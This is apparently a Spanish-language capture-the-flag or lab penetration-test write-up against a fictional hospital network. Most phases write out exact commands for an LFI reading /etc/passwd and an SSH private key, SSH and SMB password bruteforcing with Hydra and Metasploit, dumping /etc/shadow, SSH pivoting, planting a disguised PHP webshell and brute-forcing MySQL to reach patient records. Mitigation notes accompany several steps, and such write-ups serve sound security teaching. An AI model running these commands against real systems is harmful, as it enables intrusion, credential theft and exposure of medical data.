# Caso 01 — Hospital Esperanza Libre
`Web Exploitation` · `Credential Access` · `Pivoting` · `Post-Explotación`

## TL;DR

Auditoría de caja negra contra el portal público de una organización sanitaria ficticia. Un LFI sin sanitizar en `index.php` permite leer archivos del sistema y robar una clave SSH privada. Con acceso inicial se escala a lectura de `/etc/shadow`, se crackean hashes de usuarios adicionales y se descubre una segunda red interna oculta tras el host comprometido. Mediante dos túneles SSH (reenvío local y dinámico) se pivota a esa red y se compromete un segundo servidor: enumeración y bruteforce SMB vía Metasploit, subida de webshell con RCE, y finalmente acceso a MySQL para exfiltrar el registro de radiografías del hospital.

**Topología:**
```
Atacante (Kali) ──> 10.10.10.10 (DMZ / servidor web público)
                          │
                     [red interna oculta, descubierta via fping]
                          │
                          └──> 10.10.20.30 (servidor interno: FTP/SMB/MySQL)
```

---

## Fase 1 — Reconocimiento externo

Empiezo sin asumir nada, con un escaneo completo de puertos:

```bash
nmap -p- 10.10.10.10
```

Salen cinco puertos: `25/smtp`, `53/domain`, `80/http`, `443/https` y `40022` (SSH en puerto no estándar, algo que anoto para más adelante). Con eso hago un segundo pase más agresivo para sacar versiones y sistema operativo:

```bash
nmap -sV -O 10.10.10.10
```

El servidor web resulta ser Apache 2.4.52 sobre Linux.

![Recon nmap](img/01-nmap-puertos.png)
![Versión y SO](img/02-nmap-version-so.png)

---

## Fase 2 — Huella del backend web

Antes de fuzzear nada, quiero saber contra qué tecnología estoy trabajando — no es lo mismo buscar parámetros PHP que rutas de un backend en Node. Con `dirb` sobre el sitio confirmo que corre PHP:

```bash
dirb http://10.10.10.10 /usr/share/wordlists/dirb/wordlists/common.txt
```

![Backend PHP](img/03-dirb-backend-lang.png)

Saber que es PHP me va a servir dos veces: para orientar la búsqueda de parámetros ocultos más adelante, y para elegir el tipo de webshell correcto al final de la cadena.

---

## Fase 3 — Enumeración de subdominios

El puerto 53 abierto significa que el propio objetivo hace de su servidor DNS — así que en vez de fiarme del DNS público, le pregunto directamente por su estructura interna:

```bash
dnsenum --dnsserver 10.10.10.10 esperanzalibre.org
```

Aparecen `intranet.esperanzalibre.org` (resolviendo a la misma IP, 10.10.10.10) y `ftp.esperanzalibre.org` (resolviendo a **10.10.20.30**, una IP en un rango completamente distinto). Este es el primer indicio real de que hay más infraestructura detrás de la que veo desde fuera — lo guardo como objetivo secundario para cuando tenga pie en el host principal.

![dnsenum](img/04-dnsenum-subdominios.png)

---

## Fase 4 — Parámetro oculto y LFI

Con `index.php` como único punto dinámico del sitio, fuzzeo parámetros GET en vez de solo rutas — si hay un router centralizado en PHP, es candidato típico a recibir algo tipo `page` o `file`:

```bash
ffuf -u "http://10.10.10.10/index.php?FUZZ=valor" -w /usr/share/wordlists/seclists/Discovery/Web-Content/combined_words.txt
```

Sale un parámetro que no tiene nada que ver con lo que se ve en el HTML: `chocolate`.

![Parámetro oculto](img/05-ffuf-parametro-oculto.png)

Pruebo si ese parámetro permite recorrido de directorios:

```bash
curl "http://10.10.10.10/index.php?chocolate=../../../etc/passwd"
```

Confirmado — LFI. Filtrando el resultado por shells válidas identifico los usuarios reales del sistema: `medico`, `radiologo`, `enfermero`, `administracion` y `root`.

![LFI passwd](img/06-lfi-etc-passwd.png)

---

## Fase 5 — Otros recursos expuestos

Antes de seguir explotando el LFI, hago una pasada de fuerza bruta de directorios independiente (con `gobuster`, sin relación con el parámetro `chocolate`) por si hay algo más expuesto en el servidor:

```bash
gobuster dir -u http://10.10.10.10 -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-big.txt
```

Aparece `/privado`, devolviendo 401 — lo anoto, pero sin credenciales no puedo entrar por ahí, así que sigo con la vía que sí tengo abierta.

![gobuster /privado](img/07-gobuster-privado.png)

---

## Fase 6 — Mala configuración SMTP

Reviso el correo por descarte — es barato de comprobar y a veces da acceso o información de usuarios:

```bash
nmap -p 25 --script smtp-open-relay 10.10.10.10
```

El servidor resulta ser un **open relay** (16/16 tests) — se puede enviar correo suplantando cualquier dominio sin necesidad de credenciales válidas del hospital. Lo confirmo enviando un correo de prueba con `swaks`.

![Open relay](img/08-smtp-open-relay.png)

> 🛡️ **Riesgo:** phishing/spam con la credibilidad del dominio de la organización. No forma parte de la cadena de explotación pero es un hallazgo real que va directo al informe.

---

## Fase 7 — Robo de clave SSH vía LFI

Vuelvo al LFI con una idea concreta: si puedo leer cualquier archivo al que tenga acceso el proceso web, ¿puedo leer las claves SSH privadas de los usuarios que encontré en la Fase 4? Uno de ellos, `administracion`, tiene su clave dentro de `$HOME/.ssh/id_rsa`:

```bash
curl "http://10.10.10.10/index.php?chocolate=../../../home/administracion/.ssh/id_rsa"
```

Sale limpia.

![Clave SSH robada](img/09-lfi-ssh-key-admin.png)

> 🛡️ **Mitigación:** el LFI es el fallo raíz, pero que el proceso web tenga permisos de lectura sobre `/home/*/.ssh` es la segunda capa que falló. `open_basedir` en PHP y permisos correctos habrían cortado esto igualmente.

---

## Fase 8 — Acceso inicial por fuerza bruta

La clave de `administracion` no me sirvió para autenticar directamente (probablemente por passphrase o restricción de acceso). Cambio de estrategia: ya tengo usuarios reales del sistema, así que ataco SSH por diccionario contra `medico` — cuenta de uso diario, más probable de tener contraseña débil que una cuenta con nombre "administrativo":

```bash
hydra -l medico -P /usr/share/wordlists/seclists/Passwords/xato-net-10-million-passwords-10000.txt ssh://10.10.10.10:40022
```

Cae rápido: `medico:sandra`. "Sandra" es nombre propio — me lo guardo, porque este tipo de reutilización de nombres como contraseña casi nunca es un caso aislado.

![Hydra SSH](img/10-hydra-ssh-bruteforce.png)

---

## Fase 9 — Escalada de privilegios y credenciales adicionales

Ya dentro, lo primero es `sudo -l` — un segundo de coste, a veces regala la escalada entera. `medico` pertenece al grupo `sudo` y puede ejecutar `cat` sin restricciones, lo que permite volcar el shadow completo del sistema:

```bash
sudo cat /etc/shadow
```

![sudo shadow](img/11-sudo-shadow.png)

Con los hashes en mano, crackeo el de `enfermero` con John y `rockyou.txt`:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt enfermero_hash.hash
```

Sale `batman` en segundos — más confirmación de que este entorno usa contraseñas personales débiles, sin política real.

![John crack](img/11b-john-crack-enfermero.png)

> 🛡️ **Mitigación:** ninguna cuenta de aplicación debería tener `sudo` sobre binarios de lectura arbitraria (`cat`, `less`, `awk`...). [GTFOBins](https://gtfobins.github.io/) es la referencia para auditar qué NO exponer vía sudoers.

---

## Fase 10 — Descubrimiento de la red interna

Retomo la pista de la Fase 3 (el subdominio `ftp` apuntando a una IP distinta). Desde dentro del host comprometido, compruebo si esa red es alcanzable:

```bash
fping -a -g 10.10.20.0/24 2>/dev/null
```

Confirmado: hay una red interna 10.10.20.0/24 con el host **10.10.20.30** activo, invisible desde fuera. Patrón típico de una DMZ mal segmentada: el servidor público tiene una segunda interfaz hacia dentro.

![fping](img/12-fping-red-interna.png)

---

## Fase 11 — Pivoting (túnel local) y primer vistazo al servicio interno

Antes de escanear a ciegas, quiero ver qué hay ahí con mis propios ojos. Levanto un túnel SSH con reenvío **local** de un puerto concreto hacia el 80 del host interno:

```bash
ssh -L 8080:10.10.20.30:80 medico@10.10.10.10 -p 40022
```

![Túnel local](img/13-ssh-local-forward.png)

Con eso puedo navegar a `localhost:8080` desde el Kali y ver directamente qué corre ahí: resulta ser un **visor de radiografías** interno del hospital.

![Visor de radiología](img/13b-visor-radiologia.png)

---

## Fase 12 — Pivoting (túnel dinámico) y escaneo completo

El reenvío local me sirve para un puerto conocido, pero para escanear todo el host necesito algo más flexible: un túnel **dinámico** (SOCKS) que cualquier herramienta pueda atravesar vía `proxychains`:

```bash
ssh -f -N -D 9050 -p 40022 medico@10.10.10.10
```

![Túnel dinámico](img/14-ssh-dynamic-tunnel.png)

Con `proxychains4` configurado sobre ese SOCKS, repito el reconocimiento inicial pero contra el host interno:

```bash
sudo proxychains4 nmap -sT 10.10.20.30
```

Salen `21/ftp`, `80/http`, `139/445 (SMB)` y `3306/mysql` — tres servicios con autenticación es el escenario ideal para probar credenciales ya conocidas antes que fuerza bruta a ciegas.

![Escaneo interno](img/14b-proxychains-nmap-interno.png)

---

## Fase 13 — Enumeración y compromiso SMB

Primero listo los recursos compartidos sin credenciales:

```bash
sudo proxychains4 smbclient -L 10.10.20.30 -N
```

Aparecen `htmlshare` e `images`.

![Listado SMB](img/15-smbclient-list-shares.png)

En vez de ir directo a fuerza bruta, uso Metasploit para enumerar usuarios válidos del servicio SMB primero — así ataco solo cuentas que existen de verdad:

```bash
proxychains4 msfconsole -q -x "use auxiliary/scanner/smb/smb_enumusers; set RHOSTS 10.10.20.30; run"
```

Confirma la existencia de `sandra` (el mismo nombre que ya vi como contraseña de `medico` — la sospecha de reutilización de identidades sigue creciendo).

![Metasploit smb_enumusers](img/16-metasploit-smb-enumusers.png)

Con el usuario confirmado, lanzo bruteforce de contraseña por Metasploit con un diccionario filtrado de leaks reales:

```bash
proxychains4 msfconsole -q -x "use auxiliary/scanner/smb/smb_login; set RHOSTS 10.10.20.30; set SMBUser sandra; set PASS_FILE /usr/share/wordlists/seclists/Passwords/Leaked-Databases/rockyou-50.txt; run"
```

Acierta: `sandra:iloveyou`.

![SMB bruteforce](img/17-smb-bruteforce-sandra.png)

---

## Fase 14 — Acceso al share y subida de webshell

Con las credenciales, entro al share `htmlshare` — y aquí está el hallazgo crítico: es la **raíz web** del servidor, y tengo permisos de escritura.

```bash
proxychains4 smbclient //10.10.20.30/htmlshare -U sandra
```

Dentro encuentro `index.html`, `config_data.php` y una carpeta `img`.

![Contenido del share](img/18-smb-connect-htmlshare.png)

Como ya sé por la Fase 2 que el backend es PHP, subo una webshell simple renombrada para camuflarla junto a los archivos legítimos:

```bash
smb: \> put simple-backdoor.php config_data1.php
```

![Subida webshell](img/19-webshell-upload.png)

Accedo desde el navegador a través del túnel y confirmo ejecución remota de comandos, leyendo la flag del sistema:

![Flag capturada](img/19b-flag.png)

> 🛡️ **Mitigación:** un share SMB de escritura sobre la raíz web es una vía directa a RCE sin necesitar ningún exploit adicional. El servidor web nunca debería poder ejecutar archivos escritos desde un recurso de red editable por cuentas de aplicación.

---

## Fase 15 — MySQL: reutilización de contraseña y exfiltración de datos

Como cierre, quiero comprobar si la contraseña de `sandra` en SMB (`iloveyou`) se reutiliza en MySQL, con alguna variación típica (mayúsculas, números al final, etc.). En vez de probarlo a mano, genero todas las permutaciones posibles de esa cadena y ataco el servicio por fuerza bruta con MySQL-Brute:

```bash
mysqlbrute -h 10.10.20.30 -u sandra -f permutaciones.txt -p 3306
```

![MySQL bruteforce](img/20-mysqlbrute-permutaciones.png)

Con la contraseña válida, entro a la base de datos:

```bash
mysql -h 10.10.20.30 -u sandra -p
```

![Login MySQL](img/20b-mysql-login.png)

Y localizo la tabla `radiografias`, con el registro completo de estudios médicos realizados — nombre de paciente, fecha, y referencia de imagen. Es la evidencia final de impacto: desde un LFI en la web pública hasta datos médicos reales expuestos en texto claro.

![Tabla radiografías](img/20c-tabla-radiografias.png)

> 🛡️ **Mitigación:** la reutilización de contraseñas (aunque sea con variaciones) entre servicios distintos (SSH, SMB, MySQL) convierte cualquier credencial filtrada en llave maestra de toda la infraestructura. Cada servicio necesita su propio espacio de credenciales, y los datos médicos en reposo deberían estar cifrados a nivel de columna, no solo protegidos por el control de acceso de la base de datos.

---

## Reflexión general

Ningún paso individual de esta cadena fue "difícil" en el sentido de requerir un exploit sofisticado o saltar una protección robusta. Lo que compromete el sistema entero es la **acumulación de descuidos**: un parámetro sin sanitizar, una regla de sudo demasiado generosa, nombres reutilizados como contraseñas, permisos de escritura de más en un share, y esa misma contraseña reutilizada (con variaciones) en un tercer servicio. Ninguno por separado sería catastrófico con buena defensa en profundidad; encadenados, dan una intrusión completa de fuera a dentro con exfiltración de datos sensibles reales. Es la lección que más me llevo para auditar mis propios entornos: buscar patrones de descuido repetido, no solo vulnerabilidades puntuales.

---

## Resumen de la kill chain

| Fase | Técnica | Resultado |
|---|---|---|
| Recon | nmap, dirb, dnsenum | Puertos, backend PHP, subdominio con IP interna |
| Web | ffuf + LFI | Parámetro oculto, lectura de `/etc/passwd` |
| Web | gobuster | Recurso `/privado` (sin explotar) |
| Correo | nmap + swaks | Open relay SMTP |
| Web | LFI | Robo de clave SSH de `administracion` |
| Acceso inicial | Hydra (SSH bruteforce) | Credenciales `medico:sandra` |
| Escalada | grupo sudo mal configurado | Lectura de `/etc/shadow` |
| Credenciales | John the Ripper | Hash de `enfermero` crackeado |
| Descubrimiento | fping | Red interna 10.10.20.0/24 |
| Pivoting | SSH local forward | Visor de radiología interno |
| Pivoting | SSH dynamic forward + proxychains | Escaneo de 10.10.20.30 |
| Explotación SMB | Metasploit (enumusers + bruteforce) | Credenciales `sandra:iloveyou` |
| Explotación final | Subida de webshell vía SMB | RCE, flag capturada |
| Exfiltración | MySQL-Brute + MySQL | Datos médicos (tabla radiografías) |

## Herramientas utilizadas
`nmap` `dirb` `gobuster` `ffuf` `dnsenum` `swaks` `hydra` `john` `fping` `ssh` `proxychains` `metasploit` `smbclient` `mysqlbrute`
